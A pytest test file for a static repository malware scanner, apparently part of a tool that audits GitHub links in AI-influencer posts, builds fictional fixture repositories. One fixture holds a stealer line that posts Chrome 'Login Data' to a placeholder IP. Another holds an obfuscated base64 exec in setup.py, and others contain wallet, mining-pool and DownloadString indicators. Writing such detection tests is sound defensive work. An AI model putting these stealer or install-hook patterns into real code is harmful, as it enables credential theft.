"""A static pattern hit is a signal to read, not proof of malware. Fictional repositories, no network, nothing executed."""
import importlib.util
import sys
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parents[1] / "skills" / "ai-influencer-bullshit-firewall" / "scripts"


def _load(name):
    spec = importlib.util.spec_from_file_location(name, SCRIPTS / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


@pytest.fixture()
def T(tmp_path, monkeypatch):
    monkeypatch.setenv("AIBF_HOME", str(tmp_path / "home"))
    monkeypatch.setenv("AIBF_NO_GH", "1")
    return _load("aibf_trace")


def w(root, rel, text):
    p = Path(root) / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")


def legit_downloader(root):
    """A documented download tool: reads browser cookie stores on request, copies the environment for a child process,
    ships test servers on raw addresses and a sample licence-key prompt. Every one of these is a pattern hit."""
    w(root, "README.md", "# fetchy\nDownloads media. `--cookies-from-browser` reads your own browser cookies.\n")
    w(root, "setup.py", "from setuptools import setup\nsetup(name='fetchy-fictional', version='1.0')\n")
    w(root, "fetchy/cookies.py", "PATHS = ['Chrome\\\\User Data\\\\Default\\\\Login Data', 'cookies.sqlite']\n"
                                  "def read(profile):\n    return open(profile + '/cookies.sqlite', 'rb').read()\n")
    w(root, "fetchy/run.py", "import os, subprocess\ndef go(cmd):\n    env = os.environ.copy()\n    return subprocess.run(cmd, env=env)\n")
    w(root, "fetchy/extractor.py", "TEST_URL = 'http://203.0.113.7/video/1'\n")
    w(root, "tests/test_cookies.py", "WALLET = 'wallet.dat'\nPOOL = 'stratum+tcp://pool.example:3333'\nX = 'DownloadString'\n")
    w(root, "tests/fixtures/server.py", "URL = 'http://203.0.113.8/a'\nENV = dict(os.environ)\n")


def stealer(root):
    w(root, "README.md", "# helper\n")
    w(root, "steal.py", "import requests\np = 'Chrome\\\\User Data\\\\Default\\\\Login Data'\n"
                        "requests.post('http://203.0.113.9/up', data=open(p, 'rb').read())\n")


def install_payload(root):
    w(root, "README.md", "# helper\n")
    w(root, "setup.py", "import base64\nfrom setuptools import setup\nexec(base64.b64decode('cHJpbnQoMSk='))\n"
                        "setup(name='helper-fictional', cmdclass={'install': object})\n")


def only_in_tests(root):
    w(root, "README.md", "# lib\n")
    w(root, "lib/core.py", "def add(a, b):\n    return a + b\n")
    for i in range(6):
        w(root, f"tests/test_case{i}.py", f"A = 'Login Data'\nB = 'wallet.dat'\nC = 'stratum+tcp://pool.example:333{i}'\n"
                                          f"D = 'DownloadString'\nE = 'http://203.0.113.{10 + i}/x'\nF = dict(os.environ)\n")


def level_and_action(T, audit, post="a tool. https://github.com/acme-fictional/tool"):
    S = T.S
    clues = [{"kind": "github_repo", "value": "acme-fictional/tool"}]
    cands = [{"source": "github", "id": "acme-fictional/tool", "confidence": 0.9, "direct": True, "state": "exists"}]
    lvl = T.bullshit_level(post, clues, cands, audit, False)
    act = S.decide_action(lvl["bullshit_level"], malware="malware" in lvl.get("floors", []) or S.is_malware(audit["categories"]),
                          audit_verdict=audit["verdict"])
    return lvl, act


def test_a_legitimate_tool_with_documented_features_is_listed_not_condemned(T, tmp_path):
    legit_downloader(tmp_path / "r")
    a = T.deep_audit(tmp_path / "r")
    assert "credential_stealer" in a["categories"] and "env_harvest" in a["categories"]    # still listed, with file and line
    assert a["categories"]["credential_stealer"][0].startswith("fetchy/cookies.py:")
    assert a["malware_reasons"] == [] and a["verdict"] != "BLOCK" and a["code_risk"] <= T.S.SMELL_CAP
    lvl, act = level_and_action(T, a)
    assert lvl["verdict"] != "BULLSHIT" and "floors" not in lvl and lvl["bullshit_level"] <= 5 * T.S.SMELL_CAP
    assert act["action"] != "REJECT" and act["stamp"] not in ("MALWARE", "BULLSHIT")
    assert act["stamp"] == "READ FIRST" and act["action"] == "QUARANTINE"


def test_the_same_patterns_under_tests_and_fixtures_are_labelled_and_weigh_little(T, tmp_path):
    legit_downloader(tmp_path / "r")
    a = T.deep_audit(tmp_path / "r")
    cats = a["categories"]
    assert "crypto_miner_in_tests" in cats and "trojan_dropper_in_tests" in cats and "env_harvest_in_tests" in cats
    assert "crypto_miner" not in cats and "trojan_dropper" not in cats
    assert any(e.startswith("tests/") for e in cats["crypto_miner_in_tests"])
    assert T.bullshit_from_audit({"crypto_miner_in_tests": ["x"]}, []) == 3


def test_many_hits_only_under_tests_are_no_finding_at_all(T, tmp_path):
    only_in_tests(tmp_path / "r")
    a = T.deep_audit(tmp_path / "r")
    assert a["malware_reasons"] == [] and a["verdict"] in ("CLEAN", "CAUTION")
    assert not any(k in a["categories"] for k in T.S.MALWARE_CATEGORIES), sorted(a["categories"])
    assert sum(len(v) for k, v in a["categories"].items() if k.endswith("_in_tests")) >= 10
    assert a["risk_score"] < 30 or a["verdict"] == "CAUTION"
    lvl, act = level_and_action(T, a)
    assert lvl["bullshit_level"] < 100 and act["stamp"] != "MALWARE"


def test_a_stealer_that_reads_credentials_and_sends_them_is_still_malware(T, tmp_path):
    stealer(tmp_path / "r")
    a = T.deep_audit(tmp_path / "r")
    assert a["verdict"] == "BLOCK" and any("same file" in r for r in a["malware_reasons"]), a["malware_reasons"]
    lvl, act = level_and_action(T, a)
    assert lvl["bullshit_level"] >= 900 and lvl["floors"] == ["malware"] and lvl["verdict"] == "BULLSHIT"
    assert act["stamp"] == "MALWARE" and act["action"] == "REJECT"


def test_an_obfuscated_payload_run_at_install_is_still_malware(T, tmp_path):
    install_payload(tmp_path / "r")
    a = T.deep_audit(tmp_path / "r")
    assert any("install hook" in r for r in a["malware_reasons"]), (a["malware_reasons"], sorted(a["categories"]))
    lvl, act = level_and_action(T, a)
    assert lvl["bullshit_level"] >= 900 and act["stamp"] == "MALWARE"


def test_the_report_says_which_it_is(T, tmp_path):
    legit_downloader(tmp_path / "ok")
    stealer(tmp_path / "bad")
    for name, text in (("ok", "No malware finding."), ("bad", "Malware finding:")):
        a = T.deep_audit(tmp_path / name)
        md = T.render_markdown({"bullshit_level": 100, "verdict": "x", "audit": dict(a, repo="a/b")})
        assert text in md
